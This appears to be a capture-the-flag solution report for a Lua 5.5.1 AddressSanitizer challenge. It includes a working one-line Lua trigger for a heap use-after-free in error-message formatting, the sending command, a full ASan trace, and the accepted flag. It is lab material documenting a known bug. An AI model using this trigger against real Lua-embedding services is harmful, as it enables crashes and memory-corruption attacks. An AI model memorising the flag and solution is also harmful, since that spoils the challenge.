# RESULT — lua-current-asan (Lua 5.5.1 + ASan)

**SOLVED.** Flag accepted by the platform (`kind: goodFlag`, "The flag is correct.").

```
flag{1at3s7_lUa_15_useFu1_t0o_3v3N_wH3N_s36F4ult_or_M3mory_CoRRUP7i0n}
```

## How

Real heap-use-after-free in stock, unmodified Lua 5.5.1. Entry #8 of the 5.5.1 section of
<https://www.lua.org/bugs.html>: a `__name` string is freed while an error message is being
formatted, and `luaO_pushvfstring`/`addstr2buff` then `memcpy`s from the freed buffer. No fix
ships in 5.5.1.

No Lua bug needed beyond that. The program forces the freeing GC step to run inside
`luaO_pushvfstring` (via `luaM_realloc_` -> `tryagain` -> `luaC_fullgc`) by setting
`stepmul=0`, `pause=0`, holding ~20 MiB in a `__name` string and ~30 MiB in live filler strings,
then raising a type error on a table with that metatable (`o+1`). The error path formats
`attempt to perform arithmetic on a table value (<20 MiB name>)`, the GC frees the name mid-format,
and `memcpy` reads 20971520 bytes from the freed region.

## Payload

`work/remote/p.lua`, 460 bytes, one line, well under the 16384 byte cap:

```lua
collectgarbage("incremental");collectgarbage("param","stepmul",0);collectgarbage("param","pause",0);local N=20*1024*1024;local S=string.rep("a",N);local a={__name=S};S=nil;local o=setmetatable({},a);local mt={__gc=function() a.__name=nil end};local keep={};for i=1,30 do keep[i]=string.rep("x",1<<20) end;local f=function() local z=o+1 end;local t=setmetatable({},mt);t=nil;local ok,err=pcall(f);print("done",ok,type(err),#tostring(err),collectgarbage"count")
```

## Protocol note

The lane brief said to send the payload base64-encoded. That is wrong: `kit/lua-current-asan/server.py`
feeds the line straight to `lua -E -e <source>`. A base64 line is parsed as Lua and dies with
`syntax error near '=='` (see `work/remote/reply-1.txt`). The payload goes out raw, one line, no NUL.

Send command (from the repo root):

```sh
python3 scripts/withinst.py lua-current-asan bash -c \
  'python3 challenges/lua-current-asan/work/remote/send.py $HOST $PORT \
     challenges/lua-current-asan/work/remote/p.lua \
     challenges/lua-current-asan/work/remote/reply-2.txt 30'
```

`work/remote/send.py` opens the socket, writes the raw line, reads until EOF or 30 s idle, and saves
the raw reply. `reply-2.txt` holds this transcript byte-for-byte.

## Transcript (raw, `work/remote/reply-2.txt`)

```
Lua 5.5.1 (asan)
Trigger a real AddressSanitizer memory error to get the flag.
One Lua program per line (max 16384 bytes); use print() for output.
lua> =================================================================
==10==ERROR: AddressSanitizer: heap-use-after-free on address 0x7f49e4ffe800 at pc 0x5653aa144cf6 bp 0x7ffc6e0bb660 sp 0x7ffc6e0bae20
READ of size 20971520 at 0x7f49e4ffe800 thread T0
    #0 0x5653aa144cf5 in memcpy (/usr/local/bin/lua+0xd7cf5) (BuildId: 98af0bd63ebac630ecb7cf693d38e4641945945b)
    #1 0x5653aa1c647a in addstr2buff /build/lua/src/lobject.c:577
    #2 0x5653aa1c8233 in luaO_pushvfstring /build/lua/src/lobject.c:606
    #3 0x5653aa1b1236 in luaG_runerror /build/lua/src/ldebug.c:862
    #4 0x5653aa1b1518 in typeerror /build/lua/src/ldebug.c:749
    #5 0x5653aa1b1518 in luaG_typeerror /build/lua/src/ldebug.c:758
    #6 0x5653aa1b15cd in luaG_opinterror /build/lua/src/ldebug.c:792
    #7 0x5653aa1e4eaf in luaT_trybinTM /build/lua/src/ltm.c:163
    #8 0x5653aa1e4eaf in luaT_trybinTM /build/lua/src/ltm.c:150
    #9 0x5653aa1e506b in luaT_trybinassocTM /build/lua/src/ltm.c:185
    #10 0x5653aa1e506b in luaT_trybiniTM /build/lua/src/ltm.c:193
    #11 0x5653aa1ef730 in luaV_execute /build/lua/src/lvm.c:1579
    #12 0x5653aa1b6a1b in ccall /build/lua/src/ldo.c:768
    #13 0x5653aa1b6a1b in luaD_callnoyield /build/lua/src/ldo.c:786
    #14 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #15 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #16 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #17 0x5653aa210778 in luaB_pcall /build/lua/src/lbaselib.c:480
    #18 0x5653aa1b5fe6 in precallC /build/lua/src/ldo.c:657
    #19 0x5653aa1b5fe6 in luaD_precall /build/lua/src/ldo.c:726
    #20 0x5653aa1eed27 in luaV_execute /build/lua/src/lvm.c:1735
    #21 0x5653aa1b6a1b in ccall /build/lua/src/ldo.c:768
    #22 0x5653aa1b6a1b in luaD_callnoyield /build/lua/src/ldo.c:786
    #23 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #24 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #25 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #26 0x5653aa19fbf6 in docall /build/lua/src/lua.c:168
    #27 0x5653aa1a04a5 in dochunk /build/lua/src/lua.c:204
    #28 0x5653aa1a04a5 in dostring /build/lua/src/lua.c:215
    #29 0x5653aa1a0b05 in runargs /build/lua/src/lua.c:369
    #30 0x5653aa1a0b05 in pmain /build/lua/src/lua.c:757
    #31 0x5653aa1b5fe6 in precallC /build/lua/src/ldo.c:657
    #32 0x5653aa1b5fe6 in luaD_precall /build/lua/src/ldo.c:726
    #33 0x5653aa1b69dd in ccall /build/lua/src/ldo.c:766
    #34 0x5653aa1b69dd in luaD_callnoyield /build/lua/src/ldo.c:786
    #35 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #36 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #37 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #38 0x5653aa08aad0 in main /build/lua/src/lua.c:788
    #39 0x7f49e8e16ca7  (/lib/x86_64-linux-gnu/libc.so.6+0x29ca7) (BuildId: 5e5b51f4c39af9ac589408c1dc432ba390a273cc)
    #40 0x7f49e8e16d64 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x29d64) (BuildId: 5e5b51f4c39af9ac589408c1dc432ba390a273cc)
    #41 0x5653aa08afb0 in _start (/usr/local/bin/lua+0x1dfb0) (BuildId: 98af0bd63ebac630ecb7cf693d38e4641945945b)

0x7f49e4ffe800 is located 0 bytes inside of 20971521-byte region [0x7f49e4ffe800,0x7f49e63fe801)
freed by thread T0 here:
    #0 0x5653aa145c68 in free.part.0 (/usr/local/bin/lua+0xd8c68) (BuildId: 98af0bd63ebac630ecb7cf693d38e4641945945b)
    #1 0x5653aa1fb5c8 in luaL_alloc /build/lua/src/lauxlib.c:1065
    #2 0x5653aa19f256 in ctf_alloc ctf_lua.h:35
    #3 0x5653aa1be033 in freeobj /build/lua/src/lgc.c:875
    #4 0x5653aa1be19a in sweeplist /build/lua/src/lgc.c:901
    #5 0x5653aa1c2b72 in sweepstep /build/lua/src/lgc.c:1591
    #6 0x5653aa1c2b72 in singlestep /build/lua/src/lgc.c:1649
    #7 0x5653aa1c345c in luaC_runtilstate /build/lua/src/lgc.c:1698
    #8 0x5653aa1c345c in fullinc /build/lua/src/lgc.c:1775
    #9 0x5653aa1c57b1 in luaC_fullgc /build/lua/src/lgc.c:1792
    #10 0x5653aa1c5a61 in tryagain /build/lua/src/lmem.c:166
    #11 0x5653aa1c5c48 in luaM_realloc_ /build/lua/src/lmem.c:182
    #12 0x5653aa1c64b3 in addstr2buff /build/lua/src/lobject.c:564
    #13 0x5653aa1c8233 in luaO_pushvfstring /build/lua/src/lobject.c:606
    #14 0x5653aa1b1236 in luaG_runerror /build/lua/src/ldebug.c:862
    #15 0x5653aa1b1518 in typeerror /build/lua/src/ldebug.c:749
    #16 0x5653aa1b1518 in luaG_typeerror /build/lua/src/ldebug.c:758
    #17 0x5653aa1b15cd in luaG_opinterror /build/lua/src/ldebug.c:792
    #18 0x5653aa1e4eaf in luaT_trybinTM /build/lua/src/ltm.c:163
    #19 0x5653aa1e4eaf in luaT_trybinTM /build/lua/src/ltm.c:150
    #20 0x5653aa1e506b in luaT_trybinassocTM /build/lua/src/ltm.c:185
    #21 0x5653aa1e506b in luaT_trybiniTM /build/lua/src/ltm.c:193
    #22 0x5653aa1ef730 in luaV_execute /build/lua/src/lvm.c:1579
    #23 0x5653aa1b6a1b in ccall /build/lua/src/ldo.c:768
    #24 0x5653aa1b6a1b in luaD_callnoyield /build/lua/src/ldo.c:786
    #25 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #26 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #27 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #28 0x5653aa210778 in luaB_pcall /build/lua/src/lbaselib.c:480
    #29 0x5653aa1b5fe6 in precallC /build/lua/src/ldo.c:657
    #30 0x5653aa1b5fe6 in luaD_precall /build/lua/src/ldo.c:726
    #31 0x5653aa1eed27 in luaV_execute /build/lua/src/lvm.c:1735
    #32 0x5653aa1b6a1b in ccall /build/lua/src/ldo.c:768
    #33 0x5653aa1b6a1b in luaD_callnoyield /build/lua/src/ldo.c:786
    #34 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #35 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #36 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #37 0x5653aa19fbf6 in docall /build/lua/src/lua.c:168

previously allocated by thread T0 here:
    #0 0x5653aa145ec8 in realloc.part.0 (/usr/local/bin/lua+0xd8ec8) (BuildId: 98af0bd63ebac630ecb7cf693d38e4641945945b)
    #1 0x5653aa19f256 in ctf_alloc ctf_lua.h:35
    #2 0x5653aa1fb3b0 in resizebox /build/lua/src/lauxlib.c:491
    #3 0x5653aa1fe710 in prepbuffsize /build/lua/src/lauxlib.c:593
    #4 0x5653aa1fe710 in prepbuffsize /build/lua/src/lauxlib.c:577
    #5 0x5653aa21b5b4 in str_rep /build/lua/src/lstrlib.c:152
    #6 0x5653aa1b5fe6 in precallC /build/lua/src/ldo.c:657
    #7 0x5653aa1b5fe6 in luaD_precall /build/lua/src/ldo.c:726
    #8 0x5653aa1eed27 in luaV_execute /build/lua/src/lvm.c:1735
    #9 0x5653aa1b6a1b in ccall /build/lua/src/ldo.c:768
    #10 0x5653aa1b6a1b in luaD_callnoyield /build/lua/src/ldo.c:786
    #11 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #12 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #13 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #14 0x5653aa19fbf6 in docall /build/lua/src/lua.c:168
    #15 0x5653aa1a04a5 in dochunk /build/lua/src/lua.c:204
    #16 0x5653aa1a04a5 in dostring /build/lua/src/lua.c:215
    #17 0x5653aa1a0b05 in runargs /build/lua/src/lua.c:369
    #18 0x5653aa1a0b05 in pmain /build/lua/src/lua.c:757
    #19 0x5653aa1b5fe6 in precallC /build/lua/src/ldo.c:657
    #20 0x5653aa1b5fe6 in luaD_precall /build/lua/src/ldo.c:726
    #21 0x5653aa1b69dd in ccall /build/lua/src/ldo.c:766
    #22 0x5653aa1b69dd in luaD_callnoyield /build/lua/src/ldo.c:786
    #23 0x5653aa1b2b43 in luaD_rawrunprotected /build/lua/src/ldo.c:166
    #24 0x5653aa1b7a44 in luaD_pcall /build/lua/src/ldo.c:1090
    #25 0x5653aa1aad4a in lua_pcallk /build/lua/src/lapi.c:1097
    #26 0x5653aa08aad0 in main /build/lua/src/lua.c:788
    #27 0x7f49e8e16ca7  (/lib/x86_64-linux-gnu/libc.so.6+0x29ca7) (BuildId: 5e5b51f4c39af9ac589408c1dc432ba390a273cc)

SUMMARY: AddressSanitizer: heap-use-after-free (/usr/local/bin/lua+0xd7cf5) (BuildId: 98af0bd63ebac630ecb7cf693d38e4641945945b) in memcpy
Shadow bytes around the buggy address:
  0x7f49e4ffe580: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x7f49e4ffe600: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x7f49e4ffe680: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x7f49e4ffe700: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x7f49e4ffe780: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
=>0x7f49e4ffe800:[fd]fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x7f49e4ffe880: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x7f49e4ffe900: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x7f49e4ffe980: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x7f49e4ffea00: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x7f49e4ffea80: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==10==ABORTING

[ASan memory error detected] flag{1at3s7_lUa_15_useFu1_t0o_3v3N_wH3N_s36F4ult_or_M3mory_CoRRUP7i0n}
lua> ```

Top of the ASan report:

```
==10==ERROR: AddressSanitizer: heap-use-after-free on address 0x7f49e4ffe800
READ of size 20971520 at 0x7f49e4ffe800 thread T0
    #0 memcpy
    #1 addstr2buff /build/lua/src/lobject.c:577
    #2 luaO_pushvfstring /build/lua/src/lobject.c:606
    #3 luaG_runerror /build/lua/src/ldebug.c:862
    #4 typeerror /build/lua/src/ldebug.c:749
...
freed by thread T0 here:
    #2 ctf_alloc ctf_lua.h:35
    #3 freeobj /build/lua/src/lgc.c:875
    #10 tryagain /build/lua/src/lmem.c:166
    #12 addstr2buff /build/lua/src/lobject.c:564
```

The report callback in `ctf_lua.h` fired, so the server appended
`[ASan memory error detected] flag{1at3s7_lUa_15_useFu1_t0o_3v3N_wH3N_s36F4ult_or_M3mory_CoRRUP7i0n}` to the run output. Not a plain segfault: ASan detected the
error itself and the notify pipe carried the hit.

## Submission (`work/remote/submit.txt`)

```
python3 scripts/ycc.py submit lua-current-asan 'flag{1at3s7_lUa_15_useFu1_t0o_3v3N_wH3N_s36F4ult_or_M3mory_CoRRUP7i0n}'
200 {
  "kind": "goodFlag",
  "message": "The flag is correct."
}
SOLVED
```

## Files

- `work/remote/p.lua` — payload, 460 bytes, one line.
- `work/remote/send.py` — raw-line sender that saves the reply.
- `work/remote/reply-1.txt` — the failed base64 attempt (syntax error), kept as the negative control.
- `work/remote/reply-2.txt` — full raw reply with the ASan report and the flag.
- `work/remote/submit.txt` — platform acceptance.
